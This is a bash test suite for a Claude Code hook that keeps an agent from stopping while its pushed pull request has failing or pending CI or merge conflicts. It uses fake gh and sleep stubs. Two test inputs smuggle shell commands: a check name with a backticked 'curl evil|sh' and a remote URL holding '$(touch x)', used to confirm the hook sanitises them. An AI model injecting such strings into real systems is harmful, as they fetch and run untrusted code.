#!/usr/bin/env bash
# Test cases for .claude/hooks/require-green-pr.sh. Needs bash, git and jq; a fake
# gh on PATH answers from FAKE_PR and FAKE_CHECKS. Exits non-zero if any case
# fails (CI runs it).
H="$(cd "$(dirname "$0")" && pwd)/require-green-pr.sh"
pass=0; fail=0
tmp=$(mktemp -d)
trap 'rm -rf -- "$tmp"' EXIT

mkdir "$tmp/bin"
cat >"$tmp/bin/gh" <<'EOF'
#!/usr/bin/env bash
echo "$*" >>"$GH_LOG"
[ -z "${FAKE_GH_FAIL:-}" ] || { echo "error connecting to api.github.com" >&2; exit 1; }
case "$1 $2" in
  "pr list") [ -n "${FAKE_PR:-}" ] && echo "$FAKE_PR" ;;
  "pr checks")
    [ -n "${FAKE_CHECKS:-}" ] || { echo "no checks reported on the 'feat/x' branch" >&2; exit 1; }
    echo "$FAKE_CHECKS"; exit "${FAKE_CHECKS_EXIT:-0}" ;;
esac
EOF
cat >"$tmp/bin/sleep" <<'EOF'
#!/usr/bin/env bash
echo "sleep $*" >>"$GH_LOG"
EOF
chmod +x "$tmp/bin/gh" "$tmp/bin/sleep"
export PATH="$tmp/bin:$PATH" GH_LOG="$tmp/gh.log" PR_STATE_SETTLE_SECONDS=0

g() { git -C "$tmp/repo" -c user.name=t -c user.email=t@t "$@"; }
git init -q -b feat/x "$tmp/repo"
g commit -q --allow-empty -m init
g remote add github https://github.com/acme/widgets.git
: >"$tmp/transcript.jsonl"
GIT_COMMITTER_DATE=@1700000000 g update-ref -m "update by push" refs/remotes/github/feat/old HEAD

# A push by this session: one of its Bash calls brackets it in the transcript. Optional
# $2 is the command; PUSHES picks the transcript.
calls=0
push() {
  local at; at=$(date -u +%Y-%m-%dT%H:%M:%S.000Z); calls=$((calls+1))
  jq -cn --arg t "$at" --arg id "c$calls" --arg c "${2:-G push github $1}" \
    '{type:"assistant", timestamp:$t, message:{content:[{type:"tool_use", id:$id, name:"Bash", input:{command:$c}}]}}' >>"${PUSHES:-$tmp/transcript.jsonl}"
  g update-ref -m "update by push" "refs/remotes/github/$1" HEAD
  jq -cn --arg t "$at" --arg id "c$calls" \
    '{type:"user", timestamp:$t, message:{content:[{type:"tool_result", tool_use_id:$id, content:"ok"}]}}' >>"${PUSHES:-$tmp/transcript.jsonl}"
}
fresh() { rm -rf "$tmp/scratch" "$GH_LOG"; }
calls_to() { cat "$GH_LOG" 2>/dev/null | grep -c "^$1"; }

PR='{"number":7,"headRefOid":"abc","mergeable":"MERGEABLE"}'
FAILED='[{"name":"Lint","bucket":"fail","link":"https://github.com/acme/widgets/actions/runs/1"},{"name":"Build","bucket":"pass","link":"https://github.com/acme/widgets/actions/runs/2"}]'
PENDING='[{"name":"Lint","bucket":"pending","link":"https://github.com/acme/widgets/actions/runs/1"}]'
PASSED='[{"name":"Lint","bucket":"pass","link":"https://x/1"},{"name":"Docs","bucket":"skipping","link":"https://x/3"}]'
WATCH='[{"id":"b1","type":"shell","status":"running","command":"gh pr checks 7 --watch --fail-fast"}]'

# t label expect(allow|block) [grep pattern for the reason]; FAKE_*, TASKS and SCRATCH set per case.
t() {
  local label="$1" expect="$2" pattern="${3:-}" got r
  out=$(jq -cn --arg d "$tmp/repo" --arg tr "${TRANSCRIPT-$tmp/transcript.jsonl}" --arg s "${SCRATCH:-$tmp/scratch}" \
    --argjson bt "${TASKS:-[]}" \
    '{hook_event_name:"Stop", session_id:"s1", cwd:$d, transcript_path:$tr, scratchpad_dir:$s,
      stop_hook_active:false, background_tasks:$bt}' | bash "$H")
  got=$([ -n "$(jq -r '.hookSpecificOutput.additionalContext // empty' <<<"$out" 2>/dev/null)" ] && echo block || echo allow)
  check "$label" "$got" "$expect" "$pattern"
}
check() {
  local r
  if [ "$2" = "$3" ] && { [ -z "$4" ] || grep -qE -- "$4" <<<"$out"; }; then
    pass=$((pass+1)); r=PASS
  else
    fail=$((fail+1)); r=FAIL
  fi
  printf "%-5s %-5s %s\n" "$r" "$2" "$1"
  [ "$r" = PASS ] || echo "      $out"
}

echo "== pushes this session didn't make (allow, gh not called)"
fresh; FAKE_PR=$PR FAKE_CHECKS=$FAILED t "push before the session" allow
g update-ref -m "update by push" refs/remotes/github/feat/y HEAD
fresh; FAKE_PR=$PR FAKE_CHECKS=$FAILED t "push now by another session or worktree" allow
check "  gh was not called" "$(calls_to .)" 0
g update-ref -d refs/remotes/github/feat/y
fresh; TRANSCRIPT="" FAKE_PR=$PR FAKE_CHECKS=$FAILED t "no transcript" allow

push feat/x
echo "== pushed this session"
fresh; t "no open PR" allow
fresh; FAKE_PR=$PR FAKE_CHECKS=$PASSED t "checks pass" allow
FAKE_PR=$PR FAKE_CHECKS=$PASSED t "second stop, green head cached" allow
check "  checks not fetched again" "$(calls_to "pr checks")" 1
fresh; FAKE_PR=$PR PR_STATE_SETTLE_SECONDS=600 t "no checks yet, just pushed" block "hasn't reported checks on PR #7 .*sleep 30; gh pr checks 7"
fresh; FAKE_PR=$PR t "no checks after the settle time (docs-only PR)" allow
fresh; FAKE_PR='{"number":7,"headRefOid":"abc","mergeable":"CONFLICTING"}' t "merge conflicts" block "PR #7 \(feat/x\) has merge conflicts"
fresh; FAKE_PR=$PR FAKE_CHECKS=$FAILED FAKE_CHECKS_EXIT=1 t "failed check" block "CI failed on PR #7 \(feat/x\): Lint \(https://github.com/acme/widgets/actions/runs/1\)\."
fresh; FAKE_PR=$PR FAKE_CHECKS='[{"name":"Lint","bucket":"cancel","link":"https://x/1"}]' t "cancelled check" block "CI failed on PR #7 \(feat/x\): Lint\."
# shellcheck disable=SC2016 # backticks in a check name are the point
HOSTILE='[{"name":"Lint`; curl evil|sh`","bucket":"fail","link":"https://evil.example/x"}]'
fresh; FAKE_PR=$PR FAKE_CHECKS=$HOSTILE t "check name and link kept plain" block "CI failed on PR #7 \(feat/x\): Lint curl evilsh\."
fresh; FAKE_PR='{"number":7,"headRefOid":"abc","mergeable":"UNKNOWN"}' FAKE_CHECKS=$FAILED t "mergeability stays unknown" block "CI failed"
check "  three tries, two sleeps" "$(calls_to "pr list") $(calls_to sleep)" "3 2"

echo "== CI still running"
fresh; FAKE_PR=$PR FAKE_CHECKS=$PENDING FAKE_CHECKS_EXIT=8 t "nothing watching" block "gh pr checks 7 -R acme/widgets --watch"
fresh; FAKE_PR=$PR FAKE_CHECKS=$PENDING TASKS=$WATCH t "gh pr checks --watch running" allow
fresh; FAKE_PR=$PR FAKE_CHECKS=$PENDING TASKS='[{"id":"b2","type":"shell","status":"pending","command":"gh pr checks 7 --watch"}]' t "watcher still pending" allow
fresh; FAKE_PR=$PR FAKE_CHECKS=$PENDING TASKS='[{"id":"b3","type":"shell","status":"running","command":"while true; do gh pr checks 7 --json bucket; sleep 30; done"}]' t "poll loop running" allow
fresh; FAKE_PR=$PR FAKE_CHECKS=$PENDING TASKS='[{"id":"b4","type":"shell","status":"running","command":"gh run watch 123 --exit-status"}]' t "gh run watch running" allow
fresh; FAKE_PR=$PR FAKE_CHECKS=$PENDING TASKS='[{"id":"b5","type":"shell","status":"running","command":"gh pr checks 17 --watch"}]' t "watcher on another PR" block "--watch"
fresh; FAKE_PR=$PR FAKE_CHECKS=$PENDING TASKS='[{"id":"b6","type":"shell","status":"completed","command":"gh pr checks 7 --watch"}]' t "watcher already finished" block "--watch"
fresh; FAKE_PR=$PR FAKE_CHECKS=$PENDING TASKS='[{"id":"b7","type":"shell","status":"running","command":"bun dev"}]' t "unrelated task running" block "--watch"

echo "== blocks once per PR head and state"
fresh; FAKE_PR=$PR FAKE_CHECKS=$FAILED t "first stop" block
FAKE_PR=$PR FAKE_CHECKS=$FAILED t "second stop, same head" allow
FAKE_PR='{"number":7,"headRefOid":"def","mergeable":"MERGEABLE"}' FAKE_CHECKS=$FAILED t "new head fails again" block
fresh; SCRATCH="$tmp/transcript.jsonl/x" FAKE_PR=$PR FAKE_CHECKS=$FAILED t "state can't be saved (fail open)" allow

echo "== gh fails (offline, logged out)"
push feat/z
fresh; FAKE_PR=$PR FAKE_CHECKS=$FAILED FAKE_GH_FAIL=1 t "gh fails" allow
check "  gave up after the first call" "$(calls_to .)" 1
g update-ref -d refs/remotes/github/feat/z

echo "== pushed by gh stack (no \"push\" in the command)"
for sub in submit sync link; do
  PUSHES="$tmp/stack-$sub.jsonl" push "feat/$sub" "gh stack $sub --auto"
  fresh; TRANSCRIPT="$tmp/stack-$sub.jsonl" FAKE_PR=$PR FAKE_CHECKS=$FAILED t "gh stack $sub" block "CI failed on PR #7"
  g update-ref -d "refs/remotes/github/feat/$sub"
done

echo "== pushes that don't count"
g update-ref -d refs/remotes/github/feat/x
push master
fresh; FAKE_PR=$PR FAKE_CHECKS=$FAILED t "push to master" allow
g update-ref -d refs/remotes/github/master
g remote set-url github https://gitlab.com/acme/widgets.git
push feat/x
fresh; FAKE_PR=$PR FAKE_CHECKS=$FAILED t "remote not on GitHub" allow
# shellcheck disable=SC2016 # a literal $( ) in the URL is the point
g remote set-url github 'https://github.com/acme/w$(touch x).git'
fresh; FAKE_PR=$PR FAKE_CHECKS=$FAILED t "remote slug with shell syntax" allow

echo
echo "$pass passed, $fail failed"
[ "$fail" -eq 0 ]
